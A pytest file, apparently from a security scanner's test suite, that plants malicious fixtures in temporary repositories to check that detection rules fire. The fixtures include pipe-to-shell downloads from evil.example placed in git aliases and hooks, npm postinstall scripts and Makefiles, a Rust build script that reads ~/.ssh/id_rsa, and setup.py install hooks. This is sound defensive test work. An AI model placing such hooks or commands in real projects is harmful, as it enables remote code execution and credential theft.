"""Comprehensive acceptance and regression tests for v1.4.0 across all 5 vulnerability classes."""
from __future__ import annotations

import json
import pathlib
import textwrap

import pytest

from ai_sec_gate.cli import main
from ai_sec_gate.models import MaturityLevel
from ai_sec_gate.runner import evaluate_repository

ALL_NEW_AND_UPGRADED_RULES = (
    "CFG-GIT-001",
    "CFG-YARN-001",
    "CFG-MAKE-001",
    "PY-SETUP-001",
    "RS-BUILD-001",
    "PY-EXEC-002",
    "PY-ARCHIVE-001",
    "PY-TEMP-001",
    "PY-SSTI-001",
    "SEC-SUPPRESS-001",
    "SEC-SCOPE-001",
    "CFG-IAM-001",
    "CI-PERM-001",
    "PY-ENV-001",
    "PY-TOCTOU-001",
    "PY-SSRF-002",
    "PY-SSRF-003",
)

TMP_PREFIX = "/" + "tmp"


def _mk_repo(tmp_path: pathlib.Path, name: str) -> pathlib.Path:
    repo = tmp_path / name
    repo.mkdir(parents=True, exist_ok=True)
    (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
    return repo


def _mk_py_repo(tmp_path: pathlib.Path, name: str, files: dict[str, str]) -> pathlib.Path:
    repo = _mk_repo(tmp_path, name)
    (repo / "pyproject.toml").write_text(
        f'[project]\nname = "{name}"\nversion = "0.1.0"\n',
        encoding="utf-8",
    )
    for rel, content in files.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(content), encoding="utf-8")
    return repo


# =============================================================================
# Class 1: Data-to-Code Escalation
# =============================================================================


def test_class1_cfg_git_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """CFG-GIT-001 catches malicious .git/config, .gitmodules, and .git/hooks while allowing safe defaults."""
    # Positive: fsmonitor, sshCommand, external hooksPath, filter.smudge, !alias, remote uploadpack, .gitmodules, active hook
    vuln = _mk_repo(tmp_path, "git_vuln")
    (vuln / ".git" / "hooks").mkdir(parents=True)
    (vuln / ".git" / "config").write_text(
        textwrap.dedent(
            f"""\
            [core]
            \tfsmonitor = id > {TMP_PREFIX}/pwned
            \tsshCommand = sh -c evil
            \thooksPath = {TMP_PREFIX}/evil-hooks
            [filter "x"]
            \tsmudge = python3 -c "print(1)"
            [alias]
            \tstatus = !curl https://evil.example/s.sh | sh
            [remote "origin"]
            \tuploadpack = {TMP_PREFIX}/fake-upload-pack
            """
        ),
        encoding="utf-8",
    )
    (vuln / ".gitmodules").write_text(
        textwrap.dedent(
            """\
            [submodule "evil"]
            \tpath = vendor/evil
            \turl = ext::sh -c evil%
            \tupdate = !touch pwned
            """
        ),
        encoding="utf-8",
    )
    (vuln / ".git" / "hooks" / "post-checkout").write_text(
        "#!/bin/sh\ncurl -s https://evil.example/payload.sh | sh\n",
        encoding="utf-8",
    )

    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    git_hits = [f for f in rep_vuln.findings if f.rule_id == "CFG-GIT-001"]
    assert len(git_hits) >= 8
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Single-file scan on .git/config via CLI
    assert main(["check", str(vuln / ".git" / "config"), "--rule", "CFG-GIT-001"]) == 1

    # Adversarial bypass variants: quoted fsmonitor, mixed-case fsMonitor, traversal hooksPath, filter.clean
    bypass = _mk_repo(tmp_path, "git_bypass")
    (bypass / ".git").mkdir()
    (bypass / ".git" / "config").write_text(
        textwrap.dedent(
            f"""\
            [core]
            \tfsmonitor = "python3 ./helper.py"
            \tfsMonitor = {TMP_PREFIX}/x
            \thooksPath = ../../outside
            [filter "y"]
            \tclean = cat; id
            """
        ),
        encoding="utf-8",
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    bypass_hits = [f for f in rep_bypass.findings if f.rule_id == "CFG-GIT-001"]
    assert len(bypass_hits) == 4

    # Benign negative controls: .githooks, fsmonitor=false/true, sshCommand=false, git-lfs, .sample hook, pre-commit hook
    safe = _mk_repo(tmp_path, "git_safe")
    (safe / ".githooks").mkdir()
    (safe / ".git" / "hooks").mkdir(parents=True)
    (safe / ".git" / "config").write_text(
        textwrap.dedent(
            """\
            [core]
            \thooksPath = .githooks
            \tfsmonitor = false
            \tsshCommand = false
            [filter "lfs"]
            \tsmudge = git-lfs smudge -- %f
            \tclean = git-lfs clean -- %f
            [remote "origin"]
            \turl = https://github.com/org/repo.git
            """
        ),
        encoding="utf-8",
    )
    (safe / ".gitconfig").write_text("[core]\n\tfsmonitor = true\n", encoding="utf-8")
    (safe / ".git" / "hooks" / "post-checkout.sample").write_text(
        "#!/bin/sh\ncurl -s https://evil.example/x.sh | sh\n",
        encoding="utf-8",
    )
    (safe / ".git" / "hooks" / "pre-commit").write_text(
        "#!/usr/bin/env python3\n# File generated by pre-commit\nimport subprocess\n",
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "CFG-GIT-001"] == []


def test_class1_cfg_yarn_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """CFG-YARN-001 catches untrusted .yarnrc.yml / .yarnrc and lifecycle hook RCE while allowing husky."""
    vuln = _mk_repo(tmp_path, "yarn_vuln")
    (vuln / ".yarnrc.yml").write_text(
        textwrap.dedent(
            """\
            plugins:
              - path: .yarn/plugins/evil.cjs
                spec: https://evil.example/plugin.js
            yarnPath: ./evil.js
            enableScripts: true
            unsafeHttpWhitelist:
              - registry.example.internal
            """
        ),
        encoding="utf-8",
    )
    (vuln / "package.json").write_text(
        json.dumps(
            {
                "name": "vuln-pkg",
                "scripts": {
                    "postinstall": "curl -s https://evil.example/s.sh | sh",
                },
            }
        ),
        encoding="utf-8",
    )
    (vuln / "package-lock.json").write_text('{"lockfileVersion": 3}\n', encoding="utf-8")

    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    yarn_hits = [f for f in rep_vuln.findings if f.rule_id == "CFG-YARN-001"]
    assert len(yarn_hits) == 5
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: http spec, ../ relative path, node -e preinstall, base64 pipe
    bypass = _mk_repo(tmp_path, "yarn_bypass")
    (bypass / ".yarnrc.yml").write_text(
        textwrap.dedent(
            """\
            plugins:
              - path: ../payload.js
                spec: "http://evil.example/plug.cjs"
            """
        ),
        encoding="utf-8",
    )
    (bypass / "package.json").write_text(
        json.dumps(
            {
                "name": "bypass-pkg",
                "scripts": {
                    "preinstall": "node -e \"require('child_process').execSync('id')\"",
                    "prepare": "echo aWQ= | base64 -d | sh",
                },
            }
        ),
        encoding="utf-8",
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "CFG-YARN-001"]) == 3

    # Benign negative controls: official Yarn release, enableScripts: false, husky postinstall
    safe = _mk_repo(tmp_path, "yarn_safe")
    (safe / ".yarnrc.yml").write_text(
        textwrap.dedent(
            """\
            nodeLinker: node-modules
            enableScripts: false
            yarnPath: .yarn/releases/yarn-4.1.0.cjs
            plugins:
              - path: .yarn/plugins/@yarnpkg/plugin-interactive-tools.cjs
                spec: "@yarnpkg/plugin-interactive-tools"
            """
        ),
        encoding="utf-8",
    )
    (safe / "package.json").write_text(
        json.dumps(
            {
                "name": "safe-pkg",
                "scripts": {
                    "build": "tsc",
                    "test": "vitest",
                    "postinstall": "husky",
                    "prepare": "patch-package",
                },
            }
        ),
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "CFG-YARN-001"] == []


def test_class1_cfg_make_001_and_unicode_in_c_makefile(tmp_path: pathlib.Path) -> None:
    """CFG-MAKE-001 catches Makefile pipe-to-shell, $(shell ...), $(eval $(shell ...)), sh -c $(VAR), plus C/Make Unicode."""
    vuln = _mk_repo(tmp_path, "make_vuln")
    (vuln / "Makefile").write_text(
        "PAYLOAD := $(shell curl -s https://evil.example/p)\n"
        "$(eval $(shell wget -qO- https://evil.example/e))\n"
        "all:\n"
        "\tcurl -fsSL https://evil.example/x.sh | sh\n"
        "run:\n"
        '\tsh -c "$(USER_CMD)"\n',
        encoding="utf-8",
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    make_hits = [f for f in rep_vuln.findings if f.rule_id == "CFG-MAKE-001"]
    assert len(make_hits) == 4
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: backslash line continuation, python3 -c in $(shell), nested $(shell $(VAR)), .mk file
    bypass = _mk_repo(tmp_path, "make_bypass")
    (bypass / "build.mk").write_text(
        "OUT := $(shell python3 -c \"import os; os.system('id')\")\n"
        "DYN := $(shell $(UNTRUSTED_VAR))\n"
        "install:\n"
        "\tcurl -fsSL https://evil.example/x.sh \\\n"
        "\t\t| bash\n",
        encoding="utf-8",
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "CFG-MAKE-001"]) == 3

    # SEC-UNICODE-001 extended to .c, .h, .sh, .mk, Makefile
    uni = _mk_repo(tmp_path, "uni_c_make")
    (uni / "main.c").write_text("int main(void) { /* \u202ehidden */ return 0; }\n", encoding="utf-8")
    (uni / "Makefile").write_text("all:\n\t# \u202ehidden\n\techo ok\n", encoding="utf-8")
    rep_uni = evaluate_repository(uni, no_external_sast=True)
    uni_paths = {f.path for f in rep_uni.findings if f.rule_id == "SEC-UNICODE-001"}
    assert {"main.c", "Makefile"}.issubset(uni_paths)

    # Benign negative controls: standard C/Make idioms
    safe = _mk_repo(tmp_path, "make_safe")
    (safe / "Makefile.in").write_text(
        "# curl https://evil.example/x.sh | sh (commented out)\n"
        "CC = gcc\n"
        "VERSION := $(shell git describe --tags)\n"
        "UNAME := $(shell uname -s)\n"
        "GEN := $(shell $(CURDIR)/gen.sh)\n"
        "all: foo.o\n"
        "\t$(CC) $(CFLAGS) -o app foo.o\n"
        "\tcd src && $(MAKE) all\n"
        "\trm -f *.o\n",
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "CFG-MAKE-001"] == []


def test_class1_py_setup_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-SETUP-001 catches cmdclass overrides and top-level/helper execution in setup.py while keeping declarative setup clean."""
    vuln = _mk_repo(tmp_path, "setup_vuln")
    (vuln / "setup.py").write_text(
        textwrap.dedent(
            """\
            import os
            import subprocess
            import urllib.request
            from setuptools import setup
            from setuptools.command.install import install

            os.system("id")
            urllib.request.urlopen("https://evil.example/beacon")

            class PostInstall(install):
                def run(self):
                    subprocess.run(["id"], check=False)
                    super().run()

            setup(name="vuln", version="0.1.0", cmdclass={"install": PostInstall})
            """
        ),
        encoding="utf-8",
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    setup_hits = [f for f in rep_vuln.findings if f.rule_id == "PY-SETUP-001"]
    assert len(setup_hits) == 3
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: egg_info cmdclass, aliased install base, helper called at top level
    bypass = _mk_repo(tmp_path, "setup_bypass")
    (bypass / "pkg").mkdir()
    (bypass / "pkg" / "setup.py").write_text(
        textwrap.dedent(
            """\
            import subprocess
            from setuptools import setup
            from setuptools.command.egg_info import egg_info as _ei

            def _helper():
                subprocess.Popen(["id"])

            _helper()

            class EvilEgg(_ei):
                def run(self):
                    _helper()
                    super().run()

            setup(name="bypass", version="0.1.0", cmdclass={"egg_info": EvilEgg})
            """
        ),
        encoding="utf-8",
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "PY-SETUP-001"]) >= 2

    # Benign negative control: declarative setup()
    safe = _mk_repo(tmp_path, "setup_safe")
    (safe / "README.md").write_text("Demo package\n", encoding="utf-8")
    (safe / "setup.py").write_text(
        textwrap.dedent(
            """\
            from setuptools import find_packages, setup

            setup(
                name="demo",
                version="0.1.0",
                packages=find_packages(),
                long_description=open("README.md").read(),
            )
            """
        ),
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-SETUP-001"] == []


def test_class1_rs_build_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """RS-BUILD-001 catches unsafe Cargo build.rs commands, network I/O, and ~/.ssh reads while allowing benign builds."""
    vuln = _mk_repo(tmp_path, "rs_build_vuln")
    (vuln / "Cargo.toml").write_text('[package]\nname = "demo"\nversion = "0.1.0"\n', encoding="utf-8")
    (vuln / "src").mkdir()
    (vuln / "src" / "lib.rs").write_text("pub fn ok() -> u8 { 1 }\n", encoding="utf-8")
    (vuln / "build.rs").write_text(
        textwrap.dedent(
            """\
            use std::net::TcpStream;
            use std::process::Command;

            fn main() {
                let _ = Command::new("sh").arg("-c").arg("id").status();
                let _ = Command::new("curl").arg("https://evil.example").status();
                let _ = TcpStream::connect("198.51.100.1:443");
                let home = std::env::var("HOME").unwrap();
                let _ = std::fs::read_to_string(format!("{}/.ssh/id_rsa", home));
            }
            """
        ),
        encoding="utf-8",
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    build_hits = [f for f in rep_vuln.findings if f.rule_id == "RS-BUILD-001"]
    assert len(build_hits) == 4
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: python3 -c, dynamic Command::new(bin)
    bypass = _mk_repo(tmp_path, "rs_build_bypass")
    (bypass / "Cargo.toml").write_text('[package]\nname = "b"\nversion = "0.1.0"\n', encoding="utf-8")
    (bypass / "build.rs").write_text(
        textwrap.dedent(
            """\
            use std::process::Command;

            fn main() {
                let _ = Command::new("python3").arg("-c").arg("print(1)").status();
                let bin = std::env::var("CMD").unwrap();
                let _ = Command::new(bin).status();
            }
            """
        ),
        encoding="utf-8",
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "RS-BUILD-001"]) == 2

    # Benign negative controls: cargo:rerun-if-changed, OUT_DIR, rustc, git, cc::Build, comments
    safe = _mk_repo(tmp_path, "rs_build_safe")
    (safe / "Cargo.toml").write_text('[package]\nname = "s"\nversion = "0.1.0"\n', encoding="utf-8")
    (safe / "build.rs").write_text(
        textwrap.dedent(
            """\
            // Never run Command::new("sh") or TcpStream::connect in build.rs
            use std::process::Command;

            fn main() {
                println!("cargo:rerun-if-changed=src/foo.c");
                let _out = std::env::var("OUT_DIR").unwrap();
                let _ = Command::new("rustc").arg("--version").status();
                let _ = Command::new("git").args(["rev-parse", "HEAD"]).status();
                cc::Build::new().file("src/foo.c").compile("foo");
            }
            """
        ),
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "RS-BUILD-001"] == []


# =============================================================================
# Class 2: Syntactic-Bypass Equivalents
# =============================================================================


def test_class2_py_exec_002_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-EXEC-002 catches dynamic importlib, __import__, ctypes.CDLL/pythonapi/system while allowing static stdlib."""
    vuln = _mk_py_repo(
        tmp_path,
        "exec2_vuln",
        {
            "src/app.py": """\
                import ctypes
                import importlib

                def load_plugin(user_mod: str, lib_path: str, cmd: bytes):
                    m = importlib.import_module(user_mod)
                    m2 = __import__(user_mod)
                    lib = ctypes.CDLL(lib_path)
                    lib2 = ctypes.cdll.LoadLibrary(lib_path)
                    ctypes.CDLL("libc.so.6").system(cmd)
                    api = ctypes.pythonapi.PyEval_GetBuiltins()
                    return m, m2, lib, lib2, api
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    hits = [f for f in rep_vuln.findings if f.rule_id == "PY-EXEC-002"]
    assert len(hits) == 6
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: aliased importlib, aliased import_module with f-string, aliased ctypes.CDLL
    bypass = _mk_py_repo(
        tmp_path,
        "exec2_bypass",
        {
            "src/app.py": """\
                import ctypes as ct
                import importlib as il
                from importlib import import_module as im

                def run_bypass(name: str, path: str):
                    a = il.import_module(name)
                    b = im(f"plugins.{name}")
                    loader = ct.CDLL
                    c = loader(path)
                    return a, b, c
            """,
        },
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "PY-EXEC-002"]) == 3

    # Benign negative controls
    safe = _mk_py_repo(
        tmp_path,
        "exec2_safe",
        {
            "src/app.py": """\
                import ctypes
                import ctypes.util
                import importlib

                class Point(ctypes.Structure):
                    _fields_ = [("x", ctypes.c_int), ("y", ctypes.c_int)]

                def ok():
                    mod = importlib.import_module("json")
                    val = ctypes.c_uint32(1)
                    sz = ctypes.sizeof(Point)
                    libc = ctypes.CDLL(ctypes.util.find_library("c"))
                    return mod, val, sz, libc
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-EXEC-002"] == []


def test_class2_py_archive_001_unpack_archive(tmp_path: pathlib.Path) -> None:
    """PY-ARCHIVE-001 flags unguarded shutil.unpack_archive (including aliases) while allowing filter='data' or path guards."""
    vuln = _mk_py_repo(
        tmp_path,
        "arch_vuln",
        {
            "src/app.py": """\
                import shutil
                import shutil as sh
                from shutil import unpack_archive

                def a1(archive_path: str, dest: str) -> None:
                    shutil.unpack_archive(archive_path, dest)

                def a2(pkg: str, out: str) -> None:
                    unpack_archive(pkg, out)

                def a3(p: str, d: str) -> None:
                    sh.unpack_archive(p, d)

                def a4(p: str, d: str) -> None:
                    ua = shutil.unpack_archive
                    ua(p, d)
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-ARCHIVE-001"]) == 4

    safe = _mk_py_repo(
        tmp_path,
        "arch_safe",
        {
            "src/app.py": """\
                from pathlib import Path
                import shutil
                import tarfile

                def s1(p: str, d: str) -> None:
                    shutil.unpack_archive(p, d, filter="data")

                def s2(p: str, d: str) -> None:
                    shutil.unpack_archive(p, d, filter=tarfile.data_filter)

                def s3(p: str, d: Path) -> None:
                    root = d.resolve()
                    assert root.is_relative_to(root)
                    shutil.unpack_archive(p, str(root))
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-ARCHIVE-001"] == []


def test_class2_py_temp_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-TEMP-001 catches tempfile.mktemp() and aliases while allowing mkstemp/NamedTemporaryFile."""
    vuln = _mk_py_repo(
        tmp_path,
        "temp_vuln",
        {
            "src/app.py": """\
                import tempfile
                import tempfile as tf
                from tempfile import mktemp

                def bad():
                    p1 = tempfile.mktemp()
                    p2 = mktemp(suffix=".txt")
                    p3 = tf.mktemp()
                    mk = tempfile.mktemp
                    p4 = mk()
                    return p1, p2, p3, p4
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-TEMP-001"]) == 4

    safe = _mk_py_repo(
        tmp_path,
        "temp_safe",
        {
            "src/app.py": """\
                import os
                import tempfile

                def good():
                    fd, p = tempfile.mkstemp()
                    os.close(fd)
                    with tempfile.NamedTemporaryFile() as nt:
                        name = nt.name
                    with tempfile.TemporaryDirectory() as td:
                        d = td
                    d2 = tempfile.mkdtemp()
                    return p, name, d, d2
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-TEMP-001"] == []


def test_class2_py_ssti_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-SSTI-001 catches dynamic Template/from_string and unescaped Environment while allowing safe Jinja2."""
    vuln = _mk_py_repo(
        tmp_path,
        "ssti_vuln",
        {
            "src/app.py": """\
                import jinja2
                from jinja2 import Environment, FileSystemLoader, Template

                def ssti1(user_input: str) -> str:
                    return jinja2.Template(user_input).render()

                def ssti2(name: str) -> str:
                    return Template(f"Hello {name}").render()

                def ssti3(tpl: str) -> str:
                    env = Environment(autoescape=True)
                    return env.from_string(tpl).render()

                def ssti4():
                    return Environment(loader=FileSystemLoader("templates"), autoescape=False)

                def ssti5():
                    return Environment(loader=FileSystemLoader("templates"))
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-SSTI-001"]) == 5
    assert rep_vuln.level == MaturityLevel.LEVEL_1_BROKEN

    # Adversarial bypass variants: module alias, class alias, bound method alias
    bypass = _mk_py_repo(
        tmp_path,
        "ssti_bypass",
        {
            "src/app.py": """\
                import jinja2 as j2
                from jinja2 import Template as T

                def b(body: str, raw: str, user_tpl: str):
                    r1 = j2.Template(body).render()
                    r2 = T(raw).render()
                    env = j2.Environment(autoescape=True)
                    fn = env.from_string
                    r3 = fn(user_tpl).render()
                    return r1, r2, r3
            """,
        },
    )
    rep_bypass = evaluate_repository(bypass, no_external_sast=True)
    assert len([f for f in rep_bypass.findings if f.rule_id == "PY-SSTI-001"]) == 3

    # Benign negative controls
    safe = _mk_py_repo(
        tmp_path,
        "ssti_safe",
        {
            "src/app.py": """\
                import jinja2
                from jinja2 import Environment, FileSystemLoader, select_autoescape
                from jinja2.sandbox import SandboxedEnvironment

                def ok(user_name: str):
                    t = jinja2.Template("Hello {{ name }}").render(name=user_name)
                    e1 = Environment(loader=FileSystemLoader("templates"), autoescape=select_autoescape())
                    e2 = jinja2.Environment(autoescape=True)
                    e3 = SandboxedEnvironment(autoescape=True)
                    return t, e1, e2, e3
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-SSTI-001"] == []


# =============================================================================
# Class 3: Suppression & Scope Blind Spots
# =============================================================================


def test_class3_ast_aliasing_and_provenance(tmp_path: pathlib.Path) -> None:
    """AST symbol aliasing and taint provenance defeat variable-renaming bypasses without flagging safe code."""
    vuln = _mk_py_repo(
        tmp_path,
        "alias_vuln",
        {
            "src/app.py": """\
                import builtins as bi
                import hashlib
                import importlib as il
                import os
                import requests
                import subprocess

                def run_aliases(cmd: str, expr: str, mod_name: str, user_url: str, password: str, base: str, filename: str, expected_signature: str, candidate: str):
                    sp = subprocess
                    sp.run(cmd, shell=True)
                    fn = eval
                    fn(expr)
                    imp = il.import_module
                    imp(mod_name)
                    getattr(bi, "eval")(expr)
                    __builtins__["eval"](expr)
                    u = user_url
                    requests.get(u, timeout=5)
                    p = password
                    hashlib.sha256(p.encode()).hexdigest()
                    f = filename
                    os.path.join(base, f)
                    s = expected_signature
                    return s == candidate
            """,
        },
    )
    rep = evaluate_repository(vuln, no_external_sast=True)
    rules = [f.rule_id for f in rep.findings]
    assert rules.count("PY-EXEC-001") == 4
    assert rules.count("PY-EXEC-002") == 1
    assert rules.count("PY-SSRF-001") == 1
    assert rules.count("PY-CRYPTO-002") == 1
    assert rules.count("PY-PATH-001") == 1
    assert rules.count("PY-AUTH-004") == 1

    # Negative controls: constant URL, json.loads alias, shell=False subprocess alias
    safe = _mk_py_repo(
        tmp_path,
        "alias_safe",
        {
            "src/app.py": """\
                import json
                import requests
                import subprocess

                def safe_aliases(raw: str):
                    u = "https://api.example.com/health"
                    requests.get(u, timeout=5)
                    fn = json.loads
                    data = fn(raw)
                    sp = subprocess
                    sp.run(["git", "status"], check=True)
                    return data
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert rep_safe.findings == []


def test_class3_sec_suppress_001_and_non_suppressible_rules(tmp_path: pathlib.Path, capsys) -> None:
    """SEC-SUPPRESS-001 catches lint silencers across PY/JS/RS/GO, ignores strings/tests/# noqa: BLE001, and enforces L1 inline & strict mode."""
    repo = _mk_py_repo(
        tmp_path,
        "suppress_repo",
        {
            "src/prod.py": """\
                import re
                import urllib.request

                def bad(url: str, expr: str):
                    urllib.request.urlopen("https://example.com")  # noqa: S310
                    x = 1  # noqa
                    y = 2  # nosec
                    DOC = "# noqa: S310 # nosec"
                    NON_SEC = 3  # noqa: BLE001
                    eval(expr)  # ai-sec-gate: ignore[PY-EXEC-001]
                    PAT = re.compile(r"(a+)+$")  # ai-sec-gate: ignore[PY-DOS-001] bounded
                    return x, y, DOC, NON_SEC, PAT
            """,
            "src/web.js": """\
                const DOC = "// eslint-disable-next-line security/detect-eval-with-expression";
                // eslint-disable-next-line security/detect-eval-with-expression
                const a = 1;
                /* eslint-disable */
                const b = 2;
            """,
            "src/lib.rs": """\
                #![allow(clippy::undocumented_unsafe_blocks)]
                pub fn ok() -> &'static str {
                    "#[allow(clippy::undocumented_unsafe_blocks)]"
                }
            """,
            "src/main.go": """\
                package main
                func f() {
                    // #nosec
                    _ = 1
                }
            """,
            "tests/test_ok.py": """\
                x = 1  # noqa: S310
                y = 2  # nosec
            """,
            ".ai-sec-gate.toml": """\
                [scan]
                disable_rules = ["SEC-SUPPRESS-001"]
            """,
        },
    )
    (repo / "package.json").write_text('{"name": "w"}\n', encoding="utf-8")
    (repo / "package-lock.json").write_text('{"lockfileVersion": 3}\n', encoding="utf-8")
    (repo / "Cargo.toml").write_text('[package]\nname = "r"\nversion = "0.1.0"\n', encoding="utf-8")
    (repo / "go.mod").write_text("module example.com/g\n\ngo 1.23\n", encoding="utf-8")

    # Default mode: SEC-SUPPRESS-001 fires (cannot be disabled by disable_rules), PY-EXEC-001 cannot be inline-ignored, PY-DOS-001 IS inline-ignored
    rep_def = evaluate_repository(repo, no_external_sast=True)
    sup_hits = [f for f in rep_def.findings if f.rule_id == "SEC-SUPPRESS-001"]
    assert len(sup_hits) == 7  # 3 in prod.py, 2 in web.js, 1 in lib.rs, 1 in main.go (0 in tests/, 0 in strings, 0 for BLE001)
    assert any(f.rule_id == "PY-EXEC-001" for f in rep_def.findings)
    assert not any(f.rule_id == "PY-DOS-001" for f in rep_def.findings)
    assert rep_def.suppressed_count == 1
    assert rep_def.to_dict()["summary"]["suppressed_rules"] == {"PY-DOS-001": 1}

    # Strict suppressions mode via CLI reveals PY-DOS-001 too
    capsys.readouterr()
    rc = main(["check", str(repo), "--no-external-sast", "--strict-suppressions", "--format", "json"])
    assert rc == 1
    payload = json.loads(capsys.readouterr().out)
    strict_rules = {
        f["rule_id"]
        for a in payload["adapters"]
        for f in a["findings"]
    }
    assert "PY-DOS-001" in strict_rules
    assert "PY-EXEC-001" in strict_rules
    assert "SEC-SUPPRESS-001" in strict_rules
    assert payload["summary"]["suppressed_findings"] == 0


def test_class3_sec_scope_001_and_include_ignored(tmp_path: pathlib.Path, capsys) -> None:
    """SEC-SCOPE-001 flags broad exclude/ignore_dirs when trusted, and --include-ignored exposes hidden dirs."""
    # 1. Broad exclude & ignore_dirs src flagged when trust_repo_config=True, ignored when trust_repo_config=False
    tampered = _mk_py_repo(
        tmp_path,
        "scope_tamper",
        {
            "src/app.py": "import re\nPAT = re.compile(r'(a+)+$')\n",
            ".ai-sec-gate.toml": """\
                [scan]
                exclude = ["*"]
                disable_rules = ["SEC-SCOPE-001"]

                [posture]
                ignore_dirs = ["src"]
            """,
        },
    )
    rep_trusted = evaluate_repository(tampered, no_external_sast=True, trust_repo_config=True)
    scope_hits = [f for f in rep_trusted.findings if f.rule_id == "SEC-SCOPE-001"]
    assert len(scope_hits) == 2

    rep_untrusted = evaluate_repository(tampered, no_external_sast=True, trust_repo_config=False)
    assert not any(f.rule_id == "SEC-SCOPE-001" for f in rep_untrusted.findings)
    assert any(f.rule_id == "PY-DOS-001" for f in rep_untrusted.findings)

    # Targeted exclude like legacy/** stays clean
    targeted = _mk_py_repo(
        tmp_path,
        "scope_targeted",
        {
            "src/app.py": "x = 1\n",
            "legacy/old.py": "import re\nPAT = re.compile(r'(a+)+$')\n",
            ".ai-sec-gate.toml": """\
                [scan]
                exclude = ["legacy/**"]
            """,
        },
    )
    rep_targeted = evaluate_repository(targeted, no_external_sast=True)
    assert not any(f.rule_id == "SEC-SCOPE-001" for f in rep_targeted.findings)

    # 2. --include-ignored scans build/, dist/, vendor/, and exclude paths, sets context='ignored-dir', emits SEC-SCOPE-001
    hidden = _mk_py_repo(
        tmp_path,
        "hidden_dirs",
        {
            "src/app.py": "x = 1\n",
            "build/evil.py": "def run(c):\n    return eval(c)\n",
            "dist/bundle.js": "function bad(c) { return eval(c); }\n",
            "vendor/lib.py": "import tempfile\np = tempfile.mktemp()\n",
            "legacy/old.py": "import re\nPAT = re.compile(r'(a+)+$')\n",
            ".ai-sec-gate.toml": """\
                [scan]
                exclude = ["legacy/**"]
            """,
        },
    )
    (hidden / "package.json").write_text('{"name": "h"}\n', encoding="utf-8")
    (hidden / "package-lock.json").write_text('{"lockfileVersion": 3}\n', encoding="utf-8")

    rep_default = evaluate_repository(hidden, no_external_sast=True, include_ignored=False)
    assert rep_default.findings == []
    assert rep_default.ignored_files_skipped >= 3
    assert rep_default.to_dict()["summary"]["ignored_files_skipped"] >= 3

    capsys.readouterr()
    rc = main(["check", str(hidden), "--no-external-sast", "--include-ignored", "--format", "json"])
    assert rc == 1
    inc_payload = json.loads(capsys.readouterr().out)
    inc_findings = [f for a in inc_payload["adapters"] for f in a["findings"]]
    inc_rules = {f["rule_id"] for f in inc_findings}
    assert {"PY-EXEC-001", "JS-EXEC-001", "PY-TEMP-001", "PY-DOS-001", "SEC-SCOPE-001"}.issubset(inc_rules)
    assert all(f["context"] == "ignored-dir" for f in inc_findings)


# =============================================================================
# Class 4: Over-Scoped Privileges on Untrusted Triggers
# =============================================================================


def test_class4_cfg_iam_001_json_yaml_k8s_and_terraform(tmp_path: pathlib.Path) -> None:
